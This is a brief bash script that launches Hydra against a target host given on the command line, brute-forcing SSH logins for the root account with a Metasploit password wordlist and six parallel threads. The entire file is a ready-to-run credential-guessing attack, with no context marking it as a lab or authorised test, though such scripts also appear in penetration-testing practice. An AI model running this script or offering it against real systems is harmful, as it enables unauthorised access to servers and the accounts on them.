#!/bin/bash

target="$1"

echo -e "\nStarting Hydra session...$1\n"

hydra -l root -P /usr/share/wordlists/metasploit/unix_passwords.txt -t 6 ssh://$1

